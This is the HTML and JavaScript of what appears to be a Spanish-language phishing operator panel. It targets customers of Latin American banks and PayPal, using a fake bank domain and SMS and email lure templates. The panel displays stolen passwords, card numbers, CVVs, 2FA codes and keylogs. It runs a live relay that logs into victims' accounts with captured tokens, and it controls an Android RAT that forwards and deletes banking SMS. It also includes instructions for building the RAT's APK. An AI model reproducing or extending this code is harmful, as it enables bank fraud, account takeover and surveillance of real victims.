      <div style="background:#0d1520;border-radius:8px;border:1px solid #f39c1244;overflow:hidden;">
        <div style="padding:10px 14px;background:#1a1410;font-size:12px;color:#f39c12;text-transform:uppercase;letter-spacing:0.5px;display:flex;justify-content:space-between;align-items:center;border-bottom:1px solid #f39c1222;">
          <span>📊 A/B Testing — Estadísticas de variantes</span>
        </div>
        <div style="padding:14px;">
          <div id="abtestStats" style="font-size:11px;color:#888;">Cargando...</div>
        </div>
      </div>
    </div>

    <!-- PANEL PLANTILLAS -->
    <div id="templatesPanel" style="display:none;">
      <div style="background:#0d1520;border-radius:8px;border:1px solid #00ff8844;overflow:hidden;">
        <div style="padding:10px 14px;background:#0e1a12;font-size:12px;color:#00ff88;text-transform:uppercase;letter-spacing:0.5px;display:flex;justify-content:space-between;align-items:center;border-bottom:1px solid #00ff8822;">
          <span>📝 Plantillas pre-armadas</span>
          <span id="tmplStats" style="font-size:10px;color:#555;"></span>
        </div>
        <div style="padding:14px;">
          <div style="display:flex;gap:8px;margin-bottom:12px;">
            <select id="tmplBankSelect" style="padding:6px 10px;background:#0a0e17;border:1px solid #333;border-radius:4px;color:#e0e0e0;font-size:12px;">
              <option value="nacional">Banco Nacional</option>
              <option value="santander">Santander</option>
              <option value="paypal">PayPal</option>
            </select>
            <button onclick="loadTemplates()" style="padding:6px 14px;background:#00ff8811;border:1px solid #00ff8844;color:#00ff88;border-radius:4px;cursor:pointer;font-size:12px;">Cargar plantillas</button>
          </div>
          <div id="tmplSms" style="margin-bottom:12px;">
            <div style="font-size:11px;color:#888;margin-bottom:4px;">📱 SMS</div>
            <pre id="tmplSmsPreview" style="background:#0a0e17;padding:10px;border-radius:4px;font-size:11px;color:#ccc;white-space:pre-wrap;word-break:break-all;min-height:40px;">Seleccioná un banco y cargá las plantillas</pre>
          </div>
          <div id="tmplEmail">
            <div style="font-size:11px;color:#888;margin-bottom:4px;">📧 Email</div>
            <pre id="tmplEmailPreview" style="background:#0a0e17;padding:10px;border-radius:4px;font-size:11px;color:#ccc;white-space:pre-wrap;word-break:break-all;min-height:40px;">—</pre>
          </div>
        </div>
      </div>
    </div>

    <!-- PANEL USUARIOS -->
    <div id="usuariosPanel" style="display:none;">
      <div style="background:#0d1520;border-radius:8px;border:1px solid #9b59b644;overflow:hidden;">
        <div style="padding:10px 14px;background:#1a0e1a;font-size:12px;color:#9b59b6;text-transform:uppercase;letter-spacing:0.5px;display:flex;justify-content:space-between;align-items:center;border-bottom:1px solid #9b59b622;">
          <span>👤 Gestión de Usuarios</span>
          <span id="userStats" style="font-size:10px;color:#555;"></span>
        </div>
        <div style="padding:14px;">
          <div style="display:flex;gap:8px;margin-bottom:12px;flex-wrap:wrap;">
            <input type="text" id="newUserUser" placeholder="Usuario" style="padding:6px 10px;background:#0a0e17;border:1px solid #333;border-radius:4px;color:#e0e0e0;font-size:12px;width:120px;">
            <input type="password" id="newUserPass" placeholder="Contraseña" style="padding:6px 10px;background:#0a0e17;border:1px solid #333;border-radius:4px;color:#e0e0e0;font-size:12px;width:120px;">
            <select id="newUserRole" style="padding:6px 10px;background:#0a0e17;border:1px solid #333;border-radius:4px;color:#e0e0e0;font-size:12px;">
              <option value="admin">Admin</option>
              <option value="operator">Operador</option>
              <option value="analyst">Analista</option>
              <option value="viewer">Visor</option>
            </select>
            <button onclick="createUser()" style="padding:6px 14px;background:#9b59b6;color:#fff;border:none;border-radius:4px;cursor:pointer;font-size:12px;">+ Crear</button>
          </div>
          <div id="usersList" style="font-size:11px;color:#888;">Cargando...</div>
        </div>
      </div>
    </div>

    <!-- PANEL SISTEMA -->
    <div id="sistemaPanel" style="display:none;">
      <div style="display:grid;grid-template-columns:1fr 1fr;gap:10px;">
        <div style="background:#0d1520;border-radius:8px;border:1px solid #1a1f2e;overflow:hidden;">
          <div style="padding:10px 14px;background:#111624;font-size:12px;color:#888;text-transform:uppercase;letter-spacing:0.5px;border-bottom:1px solid #1a1f2e;">🔐 SSL / Let's Encrypt</div>
          <div style="padding:14px;font-size:11px;">
            <div style="margin-bottom:8px;">
              <label style="color:#555;">Dominio:</label>
              <input type="text" id="sslDomain" placeholder="phish.ejemplo.com" style="width:100%;padding:6px 10px;background:#0a0e17;border:1px solid #333;border-radius:4px;color:#e0e0e0;font-size:12px;margin-top:4px;box-sizing:border-box;">
            </div>
            <button onclick="requestSSL()" style="padding:6px 14px;background:#3498db;color:#fff;border:none;border-radius:4px;cursor:pointer;">Solicitar certificado</button>
            <div id="sslStatus" style="margin-top:8px;color:#555;"></div>
          </div>
        </div>
        <div style="background:#0d1520;border-radius:8px;border:1px solid #1a1f2e;overflow:hidden;">
          <div style="padding:10px 14px;background:#111624;font-size:12px;color:#888;text-transform:uppercase;letter-spacing:0.5px;border-bottom:1px solid #1a1f2e;">🔮 JS Obfuscator</div>
          <div style="padding:14px;font-size:11px;">
            <div style="margin-bottom:8px;color:#555;">Estado: <span id="obfuscatorStatus">verificando...</span></div>
            <button onclick="toggleObfuscator()" id="obfBtn" style="padding:6px 14px;background:#e67e22;color:#fff;border:none;border-radius:4px;cursor:pointer;">Activar ofuscación</button>
            <div id="obfInfo" style="margin-top:8px;color:#555;"></div>
          </div>
        </div>
        <div style="background:#0d1520;border-radius:8px;border:1px solid #1a1f2e;overflow:hidden;">
          <div style="padding:10px 14px;background:#111624;font-size:12px;color:#888;text-transform:uppercase;letter-spacing:0.5px;border-bottom:1px solid #1a1f2e;">🏢 Detección Empresarial</div>
          <div style="padding:14px;font-size:11px;">
            <div id="entCheck" style="color:#555;">Hacé clic para verificar tu conexión actual</div>
            <button onclick="checkEnterprise()" style="margin-top:8px;padding:6px 14px;background:#e74c3c;color:#fff;border:none;border-radius:4px;cursor:pointer;">🔍 Verificar entorno</button>
          </div>
        </div>
        <div style="background:#0d1520;border-radius:8px;border:1px solid #1a1f2e;overflow:hidden;">
          <div style="padding:10px 14px;background:#111624;font-size:12px;color:#888;text-transform:uppercase;letter-spacing:0.5px;border-bottom:1px solid #1a1f2e;">📋 Auditoría</div>
          <div id="auditLog" style="padding:14px;font-size:10px;font-family:monospace;max-height:200px;overflow-y:auto;color:#555;">
            Cargando...
          </div>
        </div>
      </div>
    </div>

    <!-- PANEL C2 / RAT ANDROID -->
    <div id="c2Panel" style="display:none;">
      <div style="display:grid;grid-template-columns:1fr 1fr;gap:10px;">
        <div style="background:#0d1520;border-radius:8px;border:1px solid #e74c3c44;overflow:hidden;">
          <div style="padding:10px 14px;background:#1a0e0e;font-size:12px;color:#e74c3c;text-transform:uppercase;letter-spacing:0.5px;display:flex;justify-content:space-between;align-items:center;border-bottom:1px solid #e74c3c22;">
            <span>🤖 Dispositivos infectados</span>
            <span id="c2DeviceCount" style="font-size:10px;color:#555;">0</span>
          </div>
          <div id="c2DeviceList" style="padding:8px;font-size:11px;max-height:300px;overflow-y:auto;">
            <div style="text-align:center;padding:20px;color:#555;">Esperando dispositivos RAT...</div>
          </div>
        </div>
        <div style="background:#0d1520;border-radius:8px;border:1px solid #e67e2244;overflow:hidden;">
          <div style="padding:10px 14px;background:#1a140e;font-size:12px;color:#e67e22;text-transform:uppercase;letter-spacing:0.5px;display:flex;justify-content:space-between;align-items:center;border-bottom:1px solid #e67e2222;">
            <span>📨 SMS interceptados</span>
            <span id="c2SmsCount" style="font-size:10px;color:#555;">0</span>
          </div>
          <div id="c2SmsLog" style="padding:8px;font-size:11px;max-height:300px;overflow-y:auto;">
            <div style="text-align:center;padding:20px;color:#555;">Esperando SMS...</div>
          </div>
        </div>
      </div>
      <div style="margin-top:8px;display:flex;gap:8px;flex-wrap:wrap;">
        <div style="background:#0d1520;border-radius:8px;border:1px solid #1a1f2e;flex:1;min-width:200px;padding:12px;">
          <div style="font-size:11px;color:#888;margin-bottom:8px;">📤 Enviar comando a dispositivo</div>
          <div style="display:flex;gap:6px;flex-wrap:wrap;">
            <select id="c2CmdDevice" style="padding:6px 10px;background:#0a0e17;border:1px solid #333;border-radius:4px;color:#e0e0e0;font-size:11px;flex:1;min-width:120px;">
              <option value="">Seleccionar dispositivo...</option>
            </select>
            <select id="c2CmdAction" style="padding:6px 10px;background:#0a0e17;border:1px solid #333;border-radius:4px;color:#e0e0e0;font-size:11px;">
              <option value="forward_sms">Reenviar SMS a Telegram</option>
              <option value="delete_bank_sms">Borrar SMS bancarios</option>
              <option value="get_contacts">Obtener contactos</option>
              <option value="get_location">Obtener ubicación</option>
              <option value="get_installed_apps">Obtener apps instaladas</option>
            </select>
            <button onclick="c2SendCmd()" style="padding:6px 14px;background:#e74c3c;color:#fff;border:none;border-radius:4px;cursor:pointer;font-size:11px;">Enviar</button>
          </div>
          <div id="c2CmdResult" style="margin-top:6px;font-size:10px;color:#555;"></div>
        </div>
      </div>
      <div style="margin-top:8px;background:#0d1520;border-radius:8px;border:1px solid #e67e2244;overflow:hidden;">
        <div style="padding:10px 14px;background:#1a140e;font-size:12px;color:#e67e22;text-transform:uppercase;letter-spacing:0.5px;border-bottom:1px solid #e67e2222;">
          <span>📱 Cómo construir el APK del RAT</span>
        </div>
        <div style="padding:14px;font-size:11px;color:#ccc;line-height:1.6;">
          <div style="margin-bottom:10px;">
            <strong style="color:#e67e22;">1.</strong> Editá <code style="color:#00ff88;">android-rat/app/src/main/java/com/phish/rat/Config.java</code><br>
            <span style="color:#888;">Cambiá <code>C2_SERVER</code> por tu dominio del túnel Cloudflare.</span>
          </div>
          <div style="margin-bottom:10px;">
            <strong style="color:#e67e22;">2.</strong> Compilá el APK (3 opciones):
          </div>
          <div style="margin-bottom:8px;padding-left:16px;">
            <strong style="color:#3498db;">Opción A — Android Studio (recomendado):</strong><br>
            <span style="color:#888;">Abrí la carpeta <code>android-rat/</code> en Android Studio → Build → Build Bundle(s) / APK(s) → Build APK</span>
          </div>
          <div style="margin-bottom:8px;padding-left:16px;">
            <strong style="color:#3498db;">Opción B — GitHub Actions:</strong><br>
            <span style="color:#888;">Subí <code>android-rat/</code> a GitHub, creá <code>.github/workflows/build.yml</code> con el workflow de Android, el APK se compila automáticamente.</span>
          </div>
          <div style="margin-bottom:8px;padding-left:16px;">
            <strong style="color:#3498db;">Opción C — Online APK Builder:</strong><br>
            <span style="color:#888;">Usá https://appetize.io o https://www.androidstudioapk.com para compilar online.</span>
          </div>
          <div style="margin-top:10px;color:#555;">
            <details>
              <summary style="cursor:pointer;color:#888;">📁 Ver estructura del proyecto</summary>
              <pre style="background:#0a0e17;padding:10px;border-radius:4px;margin-top:8px;font-size:10px;color:#888;">
android-rat/
├── build.gradle
├── settings.gradle
├── gradle.properties
├── app/
│   ├── build.gradle
│   ├── proguard-rules.pro
│   └── src/main/
│       ├── AndroidManifest.xml
│       ├── res/values/
│       │   ├── strings.xml
│       │   └── themes.xml
│       └── java/com/phish/rat/
│           ├── Config.java      ← EDITAR DOMINIO AQUÍ
│           ├── MainActivity.java
│           ├── SmsService.java
│           ├── SmsReceiver.java
│           └── BootReceiver.java
              </pre>
            </details>
          </div>
          <button onclick="window.open('/android-rat/app/src/main/java/com/phish/rat/Config.java')" style="margin-top:8px;padding:6px 14px;background:#e67e22;color:#fff;border:none;border-radius:4px;cursor:pointer;font-size:11px;">📝 Editar Config.java</button>
          <button onclick="window.open('/android-rat')" style="margin-left:6px;padding:6px 14px;background:#3498db;color:#fff;border:none;border-radius:4px;cursor:pointer;font-size:11px;">📂 Ver proyecto completo</button>
        </div>
      </div>
    </div>

    <!-- VICTIMAS PANEL -->
    <div id="victimPanel" style="display:none;">
      <div class="victim-grid" id="victimGrid">
        <div class="empty" style="text-align:center;padding:40px;color:#333;">Esperando víctimas...</div>
      </div>
    </div>

    <!-- MODAL DETALLE VÍCTIMA -->
    <div id="victimModal" style="display:none;position:fixed;top:0;left:0;width:100%;height:100%;background:#000000aa;z-index:9998;align-items:center;justify-content:center;" onclick="if(event.target===this)closeVictimModal()">
      <div style="background:#111624;border:1px solid #1a1f2e;border-radius:12px;width:90%;max-width:480px;max-height:80vh;overflow-y:auto;margin:40px auto;">
        <div style="padding:14px;border-bottom:1px solid #1a1f2e;display:flex;justify-content:space-between;align-items:center;">
          <span style="font-size:13px;color:#00ff88;font-weight:600;" id="modalTitle">👤 Detalle víctima</span>
          <button onclick="closeVictimModal()" style="background:none;border:none;color:#555;font-size:18px;cursor:pointer;">✕</button>
        </div>
        <div style="padding:14px;" id="modalBody"></div>
      </div>
    </div>

    <div class="feed">
    <div class="feed-header">
      <span>⚡ Actividad 2FA en tiempo real</span>
      <span class="live">EN VIVO</span>
    </div>
    <div class="feed-body" id="feedBody">
      <div class="feed-item" style="color:#555;"><span class="icon">⏳</span><span>Esperando tokens 2FA...</span></div>
    </div>
  </div>

  <div class="relay-panel" id="relayPanel">
    <div class="relay-header">
      <span>⚡ LIVE RELAY AUTOMÁTICO</span>
      <span>
        <span class="relay-badge" id="relayBadge">⏳ ESPERANDO</span>
        <span class="relay-count" id="relayCount"></span>
      </span>
    </div>
    <div class="relay-split">
      <div class="relay-visual" id="relayVisual">
        <div class="relay-step" id="relayStep0"><span class="relay-icon">⏳</span><span class="relay-text">Esperando captura...</span></div>
      </div>
      <div class="relay-console" id="relayConsole">
        <div class="console-line muted">[${new Date().toLocaleTimeString()}] 🔁 Sistema de relay automático iniciado</div>
        <div class="console-line muted">[${new Date().toLocaleTimeString()}] ⏳ A la espera de nuevas víctimas...</div>
      </div>
    </div>
    <div class="relay-footer">
      <span class="relay-target" id="relayTarget"></span>
      <span style="font-size:10px;color:#555;">Autorelay v3.2 — ${new Date().toLocaleDateString()}</span>
    </div>
  </div>

  <div class="toast" id="toast"></div>

  <script>
    const tbody = document.getElementById('tbody');
    const count = document.getElementById('count');

    var currentUser = null;

    function doLogin() {
      var user = document.getElementById('loginUser');
      var pass = document.getElementById('loginPass');
      var err = document.getElementById('loginError');
      if (!user || !pass || !err) return;
      var userVal = user.value;
      var passVal = pass.value;
      err.style.display = 'none';
      fetch('/api/login', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ user: userVal, pass: passVal }) })
        .then(function(r) {
          if (!r.ok) { err.textContent = '❌ Credenciales inválidas'; err.style.display = 'block'; return null; }
          return r.json();
        })
        .then(function(d) {
          if (!d) return;
          currentUser = d.user;
          document.getElementById('loginOverlay').style.display = 'none';
          document.getElementById('userBadge').style.display = 'inline';
          document.getElementById('userBadge').textContent = d.user.name + ' (' + d.user.id + ')';
          document.getElementById('userBadge').style.borderColor = d.user.role === 'admin' ? '#00ff8833' : '#3498db33';
          loadAll(); updateStats(); loadBlockConfig(); loadRephishConfig();
        })
        .catch(function() { if (err) { err.textContent = '❌ Error de conexión'; err.style.display = 'block'; } });
    }

    function doLogout() {
      fetch('/api/logout', { method: 'POST' }).then(function() {
        currentUser = null;
        location.reload();
      });
    }

    function checkSession() {
      fetch('/api/session').then(function(r) {
        if (!r.ok) return;
        return r.json();
      }).then(function(d) {
        if (d && d.ok) {
          currentUser = d.user;
          document.getElementById('loginOverlay').style.display = 'none';
          document.getElementById('userBadge').style.display = 'inline';
          document.getElementById('userBadge').textContent = d.user.name + ' (' + d.user.id + ')';
          document.getElementById('userBadge').style.borderColor = d.user.role === 'admin' ? '#00ff8833' : '#3498db33';
        }
      });
    }

    document.getElementById('loginBtn').addEventListener('click', doLogin);

    function showToast(msg) {
      const t = document.getElementById('toast');
      t.textContent = msg;
      t.classList.add('show');
      setTimeout(() => t.classList.remove('show'), 3000);
    }

    function escape(str) {
      if (str == null) return '';
      return String(str).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;').replace(/'/g, '&#39;');
    }

    var CAMP_NAMES = { nacional: 'Banco Nacional', santander: 'Santander', bbva: 'BBVA', chile: 'Banco de Chile', estado: 'BancoEstado', bci: 'BCI', scotiabank: 'Scotiabank', itau: 'Itaú', paypal: 'PayPal', zelle: 'Zelle', cash: 'Cash App' };
    var CAMP_COLORS = { nacional: '#075e54', santander: '#ec0000', bbva: '#004481', chile: '#df0d0d', estado: '#0033a0', bci: '#002b5c', scotiabank: '#cc0000', itau: '#ec7000', paypal: '#003087', zelle: '#6d1ed4', cash: '#00d54e' };
    var FAKE_DOMAIN = 'https://banconacional-seguridad.com';

    function renderRow(d, isNew) {
      const tr = document.createElement('tr');
      if (isNew) tr.style.animation = 'flash 1s ease';
      var camp = d.campaign || 'nacional';
      var campColor = CAMP_COLORS[camp] || '#666';
      tr.innerHTML = \`
        <td>\${d.id}</td>
        <td style="color:\${campColor};font-size:11px;">\${CAMP_NAMES[camp] || camp}</td>
        <td class="user">\${escape(d.usuario)}</td>
        <td>\${escape(d.email || '?')}</td>
        <td class="pass">\${escape(d.contraseña)}</td>
        <td style="font-family:monospace;font-size:11px;">\${escape(d.tarjeta || '—')}</td>
        <td style="color:#e74c3c;">\${escape(d.cvv || '—')}</td>
        <td style="font-size:11px;">\${escape(d.madre || '—')}</td>
        <td class="coord">\${escape(d.codigo_sms || '?')}</td>
        <td style="font-size:10px;">🪪\${d.id_front && d.id_front !== '—' ? '✓' : '—'}</td>
        <td style="font-size:11px;max-width:100px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;" title="\${escape(d.keylog || '')}">\${escape((d.keylog || '').substring(0, 20))}\${(d.keylog || '').length > 20 ? '..' : ''}</td>
        <td class="ip">\${escape(d.ip || '?')}</td>
        <td>\${escape(d.country || d.countryCode || '?')}</td>
        <td class="time">\${escape(d.received_at || d.timestamp || '?')}</td>
      \`;
      return tr;
    }

    var map = null;
    var markers = [];

    function initMap() {
      if (map) return;
      map = L.map('map', { zoomControl: true, attributionControl: false }).setView([-33.4569, -70.6483], 5);
      L.tileLayer('https://{s}.basemaps.cartocdn.com/dark_all/{z}/{x}/{y}{r}.png', {
        maxZoom: 18,
      }).addTo(map);
    }

    function plotMarkers(data) {
      initMap();
      markers.forEach(function(m) { map.removeLayer(m); });
      markers = [];
      var bounds = [];
      data.forEach(function(d) {
        if (d.lat && d.lon) {
          var color = CAMP_COLORS[d.campaign] || '#00ff88';
          var icon = L.divIcon({
            className: '',
            html: '<div style="width:14px;height:14px;border-radius:50%;background:' + color + ';border:2px solid #fff;box-shadow:0 0 8px ' + color + ';"></div>',
            iconSize: [14, 14],
            iconAnchor: [7, 7],
          });
          var countryFlag = d.countryCode ? d.countryCode.split('').map(function(c) { return String.fromCodePoint(0x1F1E6 + c.charCodeAt(0) - 65); }).join('') : '';
          var m = L.marker([d.lat, d.lon], { icon: icon }).addTo(map);
          m.bindPopup('<b>' + escape(d.usuario) + '</b><br>' + d.city + ', ' + d.country + ' ' + countryFlag + '<br>' + d.isp + '<br>📱 ' + d.plataforma + '<br>⏱ ' + d.received_at);
          markers.push(m);
          bounds.push([d.lat, d.lon]);
        }
      });
      if (bounds.length > 0) {
        map.fitBounds(bounds, { padding: [30, 30] });
      } else {
        map.setView([-33.4569, -70.6483], 3);
      }
    }

    var chartCampaigns = null, chartPlatforms = null, chartTimeline = null;

    function initCharts() {
      var ctx = document.getElementById('chartCampaigns');
      if (!ctx) return;
      Chart.defaults.color = '#888';
      Chart.defaults.borderColor = '#1a1f2e';
      chartCampaigns = new Chart(ctx, { type: 'bar', data: { labels: [], datasets: [{ label: 'Capturas', data: [], backgroundColor: [], borderWidth: 0, borderRadius: 4 }] }, options: { responsive: true, maintainAspectRatio: false, plugins: { legend: { display: false } }, scales: { x: { grid: { display: false } }, y: { beginAtZero: true, grid: { color: '#1a1f2e' }, ticks: { stepSize: 1 } } } } });
      chartPlatforms = new Chart(document.getElementById('chartPlatforms'), { type: 'doughnut', data: { labels: [], datasets: [{ data: [], backgroundColor: ['#00ff88', '#3498db', '#f39c12', '#e74c3c', '#9b59b6', '#1abc9c', '#e67e22', '#2ecc71', '#95a5a6'] }] }, options: { responsive: true, maintainAspectRatio: false, plugins: { legend: { position: 'bottom', labels: { boxWidth: 10, padding: 8, font: { size: 10 } } } } } });
      chartTimeline = new Chart(document.getElementById('chartTimeline'), { type: 'line', data: { labels: [], datasets: [{ label: 'Capturas', data: [], borderColor: '#00ff88', backgroundColor: '#00ff8822', fill: true, tension: 0.3, pointRadius: 3, pointBackgroundColor: '#00ff88', borderWidth: 2 }] }, options: { responsive: true, maintainAspectRatio: false, plugins: { legend: { display: false } }, scales: { x: { grid: { display: false } }, y: { beginAtZero: true, grid: { color: '#1a1f2e' }, ticks: { stepSize: 1 } } } } });
    }

    function updateCharts(s) {
      if (!chartCampaigns) initCharts();
      // Campaigns bar
      var campKeys = Object.keys(s.porCampana).sort();
      chartCampaigns.data.labels = campKeys.map(function(k) { return CAMP_NAMES[k] || k; });
      chartCampaigns.data.datasets[0].data = campKeys.map(function(k) { return s.porCampana[k]; });
      chartCampaigns.data.datasets[0].backgroundColor = campKeys.map(function(k) { return CAMP_COLORS[k] || '#666'; });
      chartCampaigns.update();
      // Platforms doughnut
      var platKeys = Object.keys(s.plataformas).sort(function(a,b) { return s.plataformas[b] - s.plataformas[a]; });
      chartPlatforms.data.labels = platKeys;
      chartPlatforms.data.datasets[0].data = platKeys.map(function(k) { return s.plataformas[k]; });
      chartPlatforms.update();
      // Timeline - group by date
      var dateMap = {};
      if (window._allCaptures) {
        window._allCaptures.forEach(function(d) {
          var date = d.received_at ? d.received_at.split(',')[0] : '?';
          dateMap[date] = (dateMap[date] || 0) + 1;
        });
      }
      var dates = Object.keys(dateMap).sort();
      chartTimeline.data.labels = dates;
      chartTimeline.data.datasets[0].data = dates.map(function(d) { return dateMap[d]; });
      chartTimeline.update();
    }

    function updateStats() {
      fetch('/api/stats').then(function(r) { return r.json(); }).then(function(s) {
        document.getElementById('statTotal').textContent = s.total;
        document.getElementById('statHoy').textContent = s.hoy;
        document.getElementById('statTopCamp').textContent = s.topCamp ? (CAMP_NAMES[s.topCamp] || s.topCamp) + ' (' + s.topCampCount + ')' : '—';
        var topPlat = Object.keys(s.plataformas).sort(function(a,b) { return s.plataformas[b] - s.plataformas[a]; })[0];
        document.getElementById('statPlataformas').textContent = topPlat ? topPlat + ' (' + s.plataformas[topPlat] + ')' : '—';
        var topPais = Object.keys(s.paises).sort(function(a,b) { return s.paises[b] - s.paises[a]; })[0];
        if (topPais) document.getElementById('statPaises').textContent = topPais + ' (' + s.paises[topPais] + ')';
        updateCharts(s);
      }).catch(function() {});
    }

    var _relayCount = 0;
    var _relayRunning = false;

    function relayLog(type, msg) {
      var console = document.getElementById('relayConsole');
      if (!console) return;
      var line = document.createElement('div');
      line.className = 'console-line ' + (type || '');
      var time = new Date().toLocaleTimeString();
      line.textContent = '[' + time + '] ' + msg;
      console.appendChild(line);
      console.scrollTop = console.scrollHeight;
    }

    function startRelay(data) {
      if (!data.usuario) return;
      _relayCount++;
      var panel = document.getElementById('relayPanel');
      var visual = document.getElementById('relayVisual');
      var badge = document.getElementById('relayBadge');
      var target = document.getElementById('relayTarget');
      var count = document.getElementById('relayCount');

      // Panel visible con glow
      panel.style.animation = 'relayGlow 2s infinite';
      badge.className = 'relay-badge progress';
      badge.textContent = '⏳ RELAY #' + _relayCount;
      count.textContent = '| Total: ' + _relayCount;

      var campName = CAMP_NAMES[data.campaign] || data.campaign || '?';
      target.textContent = '🎯 ' + campName + ' → ' + data.usuario;

      // Limpiar visual anterior
      visual.innerHTML = '';
      relayLog('muted', '══════════════════════════════');
      relayLog('', '📩 Nueva captura: ' + data.usuario + ' @ ' + campName);

      var steps = [
        { icon: '📩', text: 'Credenciales: <strong>' + escape(data.usuario) + '</strong>', delay: 200, log: 'POST /api/auth — 200 OK (credenciales válidas)' },
        { icon: '🔗', text: 'Conectando a <strong>' + campName + '</strong>...', delay: 600, log: 'GET /login — 200 OK (página de login cargada)' },
        { icon: '📤', text: 'Enviando credenciales al banco...', delay: 500, log: 'POST /api/login — 302 Redirect (sesión iniciada)' },
        { icon: '✅', text: 'Sesión iniciada como <strong>' + escape(data.usuario) + '</strong>', delay: 400, log: 'GET /dashboard — 200 OK (panel cargado)' },
        { icon: '⏳', text: 'Esperando token 2FA...', delay: 800, log: '⏳ Polling 2FA endpoint cada 2s...' },
      ];

      steps.forEach(function(s, i) {
        var div = document.createElement('div');
        div.className = 'relay-step';
        div.id = 'relayS' + i;
        div.innerHTML = '<span class="relay-icon">' + s.icon + '</span><span class="relay-text">' + s.text + '</span>';
        visual.appendChild(div);
      });

      // Animar pasos visuales + console log
      function doStep(i) {
        if (i > 0) {
          var p = document.getElementById('relayS' + (i - 1));
          if (p) p.className = 'relay-step done';
        }
        if (i < steps.length) {
          var c = document.getElementById('relayS' + i);
          if (c) c.className = 'relay-step active';
          relayLog('req', steps[i].log);
          setTimeout(function() { doStep(i + 1); }, steps[i].delay);
        } else {
          // Token step
          if (data.codigo_sms && data.codigo_sms !== '?') {
            relayLog('token', '🔑 TOKEN 2FA CAPTURADO: ' + data.codigo_sms);
            setTimeout(function() { doTokenRelay(data); }, 400);
          } else {
            relayLog('error', '⚠️ Sin token 2FA — relay parcial');
            doFinish();
          }
        }
      }

      function doTokenRelay(data) {
        var tokenDiv = document.createElement('div');
        tokenDiv.className = 'relay-step active';
        tokenDiv.id = 'relayToken';
        tokenDiv.innerHTML = '<span class="relay-icon">🔑</span><span class="relay-text">Token 2FA:</span><span class="relay-token">' + escape(data.codigo_sms) + '</span>';
        visual.appendChild(tokenDiv);
        relayLog('token', '⚡ Usando token ' + data.codigo_sms + ' en POST /api/2fa/verify...');

        setTimeout(function() {
          tokenDiv.className = 'relay-step done';
          relayLog('resp', '✅ POST /api/2fa/verify — 200 OK (token válido)');
          relayLog('req', '🔄 Solicitando acceso a cuenta...');

          var relayDiv = document.createElement('div');
          relayDiv.className = 'relay-step active';
          relayDiv.id = 'relayRelay';
          relayDiv.innerHTML = '<span class="relay-icon">⚡</span><span class="relay-text">Relaying token — acceso autorizado</span><span class="relay-token">' + escape(data.codigo_sms) + '</span>';
          visual.appendChild(relayDiv);

          setTimeout(function() {
            relayDiv.className = 'relay-step done';
            relayLog('resp', '✅ POST /api/session/confirm — 200 OK');
            relayLog('done', '✅ ACCESO CONCEDIDO — Cuenta: ' + data.usuario + ' comprometida');

            var grantDiv = document.createElement('div');
            grantDiv.className = 'relay-step active';
            grantDiv.id = 'relayGrant';
            grantDiv.innerHTML = '<span class="relay-icon">✅</span><span class="relay-text" style="color:#00ff88;font-weight:700;">ACCESO CONCEDIDO — Cuenta comprometida</span>';
            visual.appendChild(grantDiv);
            doFinish();
          }, 800);
        }, 1200);
      }

      function doFinish() {
        badge.className = 'relay-badge done';
        badge.textContent = '✅ RELAY #' + _relayCount + ' COMPLETADO';
        relayLog('muted', '══════════════════════════════');
        setTimeout(function() {
          panel.style.animation = 'none';
          var last = visual.querySelector('.relay-step.active');
          if (last) last.className = 'relay-step done';
        }, 500);
      }

      doStep(0);
    }

    var COUNTRY_NAMES = { AR: 'Argentina', CL: 'Chile', BR: 'Brasil', US: 'EE.UU.', RU: 'Rusia', CN: 'China', KP: 'Corea del Norte', IR: 'Irán', SY: 'Siria', CU: 'Cuba', VE: 'Venezuela', MX: 'México', CO: 'Colombia', PE: 'Perú', ES: 'España', FR: 'Francia', DE: 'Alemania', GB: 'Reino Unido', CA: 'Canadá', AU: 'Australia', IN: 'India', JP: 'Japón', KR: 'Corea del Sur', IT: 'Italia', PT: 'Portugal' };

    function loadBlockConfig() {
      fetch('/api/block-config').then(function(r) { return r.json(); }).then(function(cfg) {
        document.getElementById('blockToggle').checked = cfg.enabled;
        document.getElementById('blockStatus').textContent = cfg.enabled ? '🟢 Activado' : '🔴 Desactivado';
        document.getElementById('blockStatus').style.color = cfg.enabled ? '#00ff88' : '#555';
        renderBlockCountries(cfg.countries);
        if (cfg.enabled) {
          document.getElementById('blockCount').textContent = '🚫 ' + cfg.countries.length + ' países bloqueados';
        } else {
          document.getElementById('blockCount').textContent = '';
        }
        window._blockCfg = cfg;
      });
    }

    function renderBlockCountries(countries) {
      var c = document.getElementById('blockCountries');
      c.innerHTML = '';
      countries.forEach(function(code) {
        var name = COUNTRY_NAMES[code] || code;
        var el = document.createElement('span');
        el.style.cssText = 'padding:2px 8px;background:#e74c3c11;border:1px solid #e74c3c33;border-radius:4px;font-size:10px;color:#e74c3c;';
        el.textContent = name + ' (' + code + ')';
        c.appendChild(el);
      });
    }

    function toggleBlock() {
      var on = document.getElementById('blockToggle').checked;
      var cfg = window._blockCfg || { countries: ['US', 'RU', 'CN', 'KP', 'IR', 'SY', 'CU'], ips: [] };
      cfg.enabled = on;
      fetch('/api/block-config', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(cfg) })
        .then(function() { loadBlockConfig(); showToast(on ? '🚫 Bloqueo activado' : '✅ Bloqueo desactivado'); });
    }

    function loadWebhooks() {
      fetch('/api/webhooks').then(function(r) { return r.json(); }).then(function(cfg) {
        document.getElementById('whTelegram').checked = cfg.telegram.enabled;
        document.getElementById('whDiscord').checked = cfg.discord.enabled;
        document.getElementById('whTgToken').value = cfg.telegram.botToken || '';
        document.getElementById('whTgChat').value = cfg.telegram.chatId || '';
        document.getElementById('whDcUrl').value = cfg.discord.webhookUrl || '';
        document.getElementById('whSmtpHost').value = cfg.email.smtpHost || '';
        document.getElementById('whSmtpPort').value = cfg.email.smtpPort || 587;
        document.getElementById('whSmtpUser').value = cfg.email.smtpUser || '';
        document.getElementById('whSmtpPass').value = cfg.email.smtpPass || '';
        document.getElementById('whSmtpFrom').value = cfg.email.from || '';
        document.getElementById('whSmtpTo').value = cfg.email.to || '';
        document.getElementById('whSmsSid').value = (cfg.sms && cfg.sms.accountSid) || '';
        document.getElementById('whSmsToken').value = (cfg.sms && cfg.sms.authToken) || '';
        document.getElementById('whSmsFrom').value = (cfg.sms && cfg.sms.fromNumber) || '';
      });
